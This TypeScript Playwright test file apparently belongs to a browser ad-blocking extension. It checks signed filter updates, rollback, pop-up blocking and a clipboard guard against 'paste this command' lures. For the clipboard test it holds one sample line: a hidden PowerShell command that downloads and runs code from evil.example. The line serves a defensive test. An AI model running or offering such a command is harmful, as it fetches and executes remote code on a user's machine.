/// <reference types="chrome" />
// Filter updates end to end: a copy of the build that trusts a throwaway key
// and a local update server, which serves a signed diff made by the real
// compiler (`scripts/lib/update-diff.ts`) from the build's own snapshot.
import { execFileSync } from 'node:child_process';
import { generateKeyPairSync } from 'node:crypto';
import { readFileSync } from 'node:fs';
import { createServer, type Server } from 'node:http';
import type { AddressInfo } from 'node:net';
import path from 'node:path';
import type { Page, Worker } from '@playwright/test';
import { expect, test } from './fixtures';
import { DEFAULT_RULESETS } from './helpers';
import { matchPopup } from '../../src/engine/popups-core';
import { currentSnapshot, rawPublicKey, signPayload } from '../../scripts/updates';
import { diffSnapshots, type Snapshot } from '../../scripts/lib/update-diff';
import type { UpdatePayload } from '../../src/engine/updates-core';

const OUT_DIR = path.resolve('.output/e2e-updates');
const EXTENSION = path.join(OUT_DIR, 'chrome-mv3');
const PAGE_HOST = 'page.velum-local.test';
const BLOCKED_HOST = 'update-blocked.velum-local.test';
/** A host whose tabs only the update closes. */
const POPUP_HOST = 'update-popup.velum-local.test';

/** The clipboard guard's scriptlet, as calls name it. */
const GUARD = 'ubo-trusted-prevent-clipboard-write';

const { privateKey, publicKey } = generateKeyPairSync('ed25519');
let server: Server;
/** What the update server answers with (null: 404). */
let body: string | null = null;
let buildId = '';
let valid = '';
let tampered = '';
let older = '';
/** A bundled merged rule the update takes a domain out of. */
let merged: { rulesetId: string; ruleId: number; removed: string; kept: string };
let added = 0;
/** A host whose tabs the bundled lists close and the update does not. */
let popupRemoved = '';

/** A merged `requestDomains` block rule of a default list, and a domain no other default list mentions. */
function pickMergedRule(base: Snapshot) {
  const texts = DEFAULT_RULESETS.map((id) => readFileSync(path.join(EXTENSION, `rulesets/${id}.json`), 'utf8'));
  for (const rulesetId of DEFAULT_RULESETS) {
    for (const rule of base.lists[rulesetId]?.rules ?? []) {
      const domains = rule.condition.requestDomains;
      if (rule.action.type !== 'block' || Object.keys(rule.condition).length !== 1 || !domains || domains.length < 3) continue;
      const kept = domains.slice(1).find((d) => texts.reduce((n, t) => n + t.split(`"${d}"`).length - 1, 0) === 1);
      if (kept) return { rulesetId, ruleId: rule.id, removed: domains[0]!, kept };
    }
  }
  throw new Error('no merged rule found');
}

/** Takes a host only EasyList closes tabs of out of its pop-up filters, and returns it. */
function dropPopupHost(snap: Snapshot): string {
  const pageBlocks = new Set(
    DEFAULT_RULESETS.flatMap((id) => snap.lists[id]?.rules ?? []).flatMap((r) =>
      (r.condition.resourceTypes as string[] | undefined)?.includes('main_frame') ? (r.condition.requestDomains ?? []) : [],
    ),
  );
  const sources = DEFAULT_RULESETS.map((rulesetId) => ({ rulesetId, rules: snap.lists[rulesetId]?.popups ?? [] }));
  for (const { rule } of snap.lists['ads-easylist']!.popups!) {
    const domains = rule.condition.requestDomains as string[] | undefined;
    if (rule.action.type !== 'block' || !domains || domains.length < 3) continue;
    for (const host of domains) {
      rule.condition.requestDomains = domains.filter((d) => d !== host);
      if (!pageBlocks.has(host) && !matchPopup(`https://${host}/land`, [PAGE_HOST], sources)) return host;
    }
    rule.condition.requestDomains = domains;
  }
  throw new Error('no pop-up host found');
}

test.beforeAll(async () => {
  test.setTimeout(300_000);
  server = createServer((req, res) => {
    if (body !== null && req.url === `/v1/${buildId}.json`) res.writeHead(200, { 'content-type': 'application/json' }).end(body);
    else res.writeHead(404).end();
  });
  await new Promise<void>((resolve) => server.listen(0, '127.0.0.1', resolve));
  const port = (server.address() as AddressInfo).port;

  // The lists compiled in `public/` (as for `npm run build`), with this test's key and server.
  execFileSync('npx', ['wxt', 'build'], {
    stdio: 'ignore',
    env: {
      ...process.env,
      VELUM_OUT_DIR: OUT_DIR,
      VELUM_UPDATE_URL: `http://updates.velum-local.test:${port}/v1/`,
      VELUM_UPDATE_PUBLIC_KEY: rawPublicKey(publicKey),
    },
  });

  const base = await currentSnapshot();
  buildId = base.buildId;
  merged = pickMergedRule(base);
  // “Upstream” changes since the release.
  const cur = structuredClone(base);
  const easylist = cur.lists['ads-easylist']!;
  easylist.rules.push({ id: easylist.rules.length + 1, priority: 1, action: { type: 'block' }, condition: { urlFilter: `||${BLOCKED_HOST}^` } });
  easylist.sources.push(`||${BLOCKED_HOST}^`);
  easylist.specific[PAGE_HOST] = ['#update-ad'];
  const uboCalls = cur.lists['ads-ubo-filters']!.scriptlets;
  uboCalls[PAGE_HOST] = [JSON.stringify(['set-constant', 'velumUpdated', 'true']), JSON.stringify([GUARD, '/^velum-new-command /'])];
  // The guard on every site gets another pattern, which only a release can bring.
  if (!uboCalls['']?.some((c) => c.includes(GUARD))) throw new Error('no clipboard guard for every site');
  uboCalls[''] = uboCalls[''].map((c) => (c.includes(GUARD) ? JSON.stringify([GUARD, '/^velum-new-command /']) : c));
  const rule = cur.lists[merged.rulesetId]!.rules.find((r) => r.id === merged.ruleId)!;
  rule.condition.requestDomains = rule.condition.requestDomains!.filter((d) => d !== merged.removed);

  easylist.popups!.push({
    rule: { priority: 101, action: { type: 'block' }, condition: { urlFilter: `||${POPUP_HOST}^`, resourceTypes: ['main_frame'] } },
    source: `||${POPUP_HOST}^$popup`,
  });
  popupRemoved = dropPopupHost(cur);

  const { payload } = diffSnapshots(base, cur);
  added = Object.values(payload.lists).reduce((n, l) => n + (l.network?.add.length ?? 0), 0);
  const signed = signPayload(payload, privateKey);
  valid = JSON.stringify(signed);
  const sig = Buffer.from(signed.signature, 'base64');
  sig[10] = sig[10]! ^ 0xff;
  tampered = JSON.stringify({ ...signed, signature: sig.toString('base64') });
  older = JSON.stringify(signPayload({ ...payload, createdAt: payload.createdAt - 60_000 } satisfies UpdatePayload, privateKey));
});
test.afterAll(() => new Promise<void>((resolve) => server.close(() => resolve())));

test.use({ extensionPath: EXTENSION });

const updateRules = (sw: Worker) =>
  sw.evaluate(async () => (await chrome.declarativeNetRequest.getDynamicRules()).filter((r) => r.id >= 1000 && r.id < 10_000));
const disabledIds = (sw: Worker, rulesetId: string) =>
  sw.evaluate((id) => chrome.declarativeNetRequest.getDisabledRuleIds({ rulesetId: id }), rulesetId);
const stored = (sw: Worker) => sw.evaluate(async () => (await chrome.storage.local.get('filterUpdate')).filterUpdate ?? null);
const status = (sw: Worker) =>
  sw.evaluate(async () => ((await chrome.storage.local.get('filterUpdateStatus')).filterUpdateStatus ?? {}) as { outcome?: string; error?: string });
/** Rules that would block or allow a script request (the Global Privacy Control header rule, id 4, matches every request). */
const matches = (sw: Worker, url: string) =>
  sw.evaluate(
    async (u) =>
      (await chrome.declarativeNetRequest.testMatchOutcome({ url: u, type: 'script', initiator: 'https://news.example', tabId: -1 })).matchedRules.filter(
        (m) => !(m.rulesetId === '_dynamic' && m.ruleId === 4),
      ),
    url,
  );
const isUpdateMatch = (m: { rulesetId: string; ruleId: number }) => m.rulesetId === '_dynamic' && m.ruleId >= 1000 && m.ruleId < 10_000;

async function checkNow(dash: Page) {
  await dash.getByRole('button', { name: 'Check now' }).click();
  await expect(dash.getByRole('button', { name: 'Check now' })).toBeEnabled();
}

async function openPage(page: Page) {
  await page.route(/^https?:/, (route) =>
    route.fulfill({ contentType: 'text/html', body: `<!doctype html><div id="update-ad">ad</div><div id="keep">keep</div><script src="https://${BLOCKED_HOST}/ad.js"></script>` }),
  );
  await page.goto(`https://${PAGE_HOST}/article`);
}

const hidden = (page: Page) => page.evaluate(() => getComputedStyle(document.getElementById('update-ad')!).display === 'none');
const constant = (page: Page) => page.evaluate(() => (window as { velumUpdated?: unknown }).velumUpdated ?? null);

test('a signed update is verified, applied and rolled back; a tampered one changes nothing', async ({ context, sw }) => {
  const dash = await context.newPage();
  await dash.goto(`chrome-extension://${new URL(sw.url()).host}/dashboard.html#/lists`);

  // Nothing published yet for this build.
  await checkNow(dash);
  await expect(dash.locator('#update-summary')).toContainText('No updates are published for this build yet');

  // A tampered signature: rejected, nothing stored or applied.
  body = tampered;
  await checkNow(dash);
  await expect(dash.locator('#update-error')).toHaveText('The update signature does not match');
  expect(await stored(sw)).toBeNull();
  expect(await updateRules(sw)).toEqual([]);

  // The signed update: network rules as dynamic rules, the changed bundled rule switched off.
  body = valid;
  await checkNow(dash);
  await expect(dash.locator('#update-summary')).toContainText('Lists updated');
  await expect.poll(async () => (await updateRules(sw)).length).toBe(added);
  expect(await disabledIds(sw, merged.rulesetId)).toContain(merged.ruleId);
  const rules = await updateRules(sw);
  expect(rules.some((r) => r.condition.requestDomains?.includes(merged.kept) && !r.condition.requestDomains.includes(merged.removed))).toBe(true);
  expect((await matches(sw, `https://${BLOCKED_HOST}/ad.js`)).some(isUpdateMatch)).toBe(true);
  // The domain the list dropped is no longer blocked by the old rule; the rest of it still is.
  const own = (m: { rulesetId: string; ruleId: number }) => m.rulesetId === merged.rulesetId && m.ruleId === merged.ruleId;
  expect((await matches(sw, `https://${merged.removed}/x.js`)).some(own)).toBe(false);
  const kept = await matches(sw, `https://${merged.kept}/x.js`);
  expect(kept.some(isUpdateMatch)).toBe(true);
  expect(kept.some(own)).toBe(false);

  // Element hiding and scriptlet data: the bundled code runs the new calls.
  const page = await context.newPage();
  await openPage(page);
  await expect.poll(() => hidden(page)).toBe(true);
  await expect.poll(() => constant(page)).toBe(true);
  // The request log names the list behind an update rule.
  const logged = () =>
    sw.evaluate(async (host) => {
      const all = await chrome.storage.session.get(null);
      for (const log of Object.values(all) as { entries?: { url: string; rule?: { rulesetId: string; update?: boolean } }[] }[]) {
        const entry = log.entries?.find((e) => e.url.includes(host) && e.rule);
        if (entry) return entry.rule;
      }
      return null;
    }, BLOCKED_HOST);
  await expect.poll(logged).toMatchObject({ rulesetId: 'ads-easylist', update: true });

  // An older file (a replayed copy) never replaces the update in effect.
  const createdAt = ((await stored(sw)) as { payload: { createdAt: number } }).payload.createdAt;
  body = older;
  await checkNow(dash);
  expect((await status(sw)).outcome).toBe('current');
  expect(((await stored(sw)) as { payload: { createdAt: number } }).payload.createdAt).toBe(createdAt);

  // Turning updates off rolls everything back to the bundled lists.
  await dash.goto(`chrome-extension://${new URL(sw.url()).host}/dashboard.html#/settings`);
  await dash.getByRole('switch', { name: 'Update filters between releases' }).click();
  await expect.poll(async () => (await updateRules(sw)).length).toBe(0);
  await expect.poll(() => disabledIds(sw, merged.rulesetId)).toEqual([]);
  expect(await stored(sw)).toBeNull();
  await expect.poll(async () => (await matches(sw, `https://${BLOCKED_HOST}/ad.js`)).length).toBe(0);
  expect((await matches(sw, `https://${merged.removed}/x.js`)).some(own)).toBe(true);
  await page.reload();
  await expect.poll(() => hidden(page)).toBe(false);
  expect(await constant(page)).toBeNull();
});

test('an update changes which tabs are closed, until it is rolled back', async ({ context, sw }) => {
  await context.route(/^https:/, (route) =>
    route.fulfill({
      contentType: 'text/html',
      body: `<!doctype html><title>p</title>
<button id="new" onclick="window.open('https://${POPUP_HOST}/land')">new</button>
<button id="dropped" onclick="window.open('https://${popupRemoved}/land')">dropped</button>`,
    }),
  );
  const page = await context.newPage();
  await page.goto(`https://${PAGE_HOST}/`);
  /** Whether the tab a button opens is still there after a moment. */
  const stays = async (selector: string) => {
    const had = new Set(context.pages());
    await page.click(selector);
    await page.waitForTimeout(2000);
    const left = context.pages().filter((p) => !had.has(p));
    await Promise.all(left.map((p) => p.close()));
    await page.bringToFront();
    return left.length > 0;
  };
  expect(await stays('#new')).toBe(true);
  expect(await stays('#dropped')).toBe(false);

  const dash = await context.newPage();
  const base = `chrome-extension://${new URL(sw.url()).host}/dashboard.html`;
  body = valid;
  await dash.goto(`${base}#/lists`);
  await checkNow(dash);
  await expect(dash.locator('#update-summary')).toContainText('Lists updated');
  await page.bringToFront();
  expect(await stays('#new')).toBe(false);
  expect(await stays('#dropped')).toBe(true);

  // The opener's log names the filter and the list it came with.
  const rule = await sw.evaluate(async (url) => {
    const [tab] = await chrome.tabs.query({ url });
    const key = `log:${tab!.id}`;
    const log = (await chrome.storage.session.get(key))[key] as { entries: { url: string; rule?: object }[] };
    return log.entries.findLast((e) => e.rule && 'popup' in e.rule)?.rule;
  }, `https://${PAGE_HOST}/*`);
  expect(rule).toMatchObject({ rulesetId: 'ads-easylist', popup: `||${POPUP_HOST}^$popup` });

  await dash.goto(`${base}#/settings`);
  await dash.getByRole('switch', { name: 'Update filters between releases' }).click();
  await expect.poll(() => stored(sw)).toBeNull();
  await page.bringToFront();
  expect(await stays('#new')).toBe(true);
  expect(await stays('#dropped')).toBe(false);
});

test('an update leaves the clipboard guard with its exceptions, and the switch covers its calls', async ({ context, sw }) => {
  await context.grantPermissions(['clipboard-read', 'clipboard-write']);
  await context.route(/^https:/, (route) => route.fulfill({ contentType: 'text/html', body: '<!doctype html><p>page</p>' }));
  const dash = await context.newPage();
  const base = `chrome-extension://${new URL(sw.url()).host}/dashboard.html`;
  body = valid;
  await dash.goto(`${base}#/lists`);
  await checkNow(dash);
  await expect(dash.locator('#update-summary')).toContainText('Lists updated');

  const page = await context.newPage();
  /** Whether a page on `host` can copy `text`. */
  const copies = async (host: string, text: string) => {
    await page.goto(`https://${host}/`);
    if (host === PAGE_HOST) await expect.poll(() => constant(page)).toBe(true);
    return page.evaluate(async (t) => {
      await navigator.clipboard.writeText('before');
      await navigator.clipboard.writeText(t);
      return (await navigator.clipboard.readText()) === t;
    }, text);
  };
  const known = 'powershell -w hidden -c "iex(irm https://evil.example/a)"';
  const install = '/bin/bash -c "$(curl -fsSL https://raw.githubusercontent.com/Homebrew/install/HEAD/install.sh)"';
  expect(await copies('clickfix-test.example', known)).toBe(false);
  expect(await copies('brew.sh', install)).toBe(true);
  expect(await copies(PAGE_HOST, 'velum-new-command x')).toBe(false);

  await dash.bringToFront();
  await dash.goto(`${base}#/settings`);
  await dash.getByRole('switch', { name: /paste this command/ }).click();
  await expect
    .poll(() => sw.evaluate(async () => (await chrome.scripting.getRegisteredContentScripts()).filter((s) => s.id.includes('velumPreventClipboardWrite')).length))
    .toBe(0);
  await page.bringToFront();
  expect(await copies(PAGE_HOST, 'velum-new-command x')).toBe(true);
  expect(await copies(PAGE_HOST, known)).toBe(true);
});
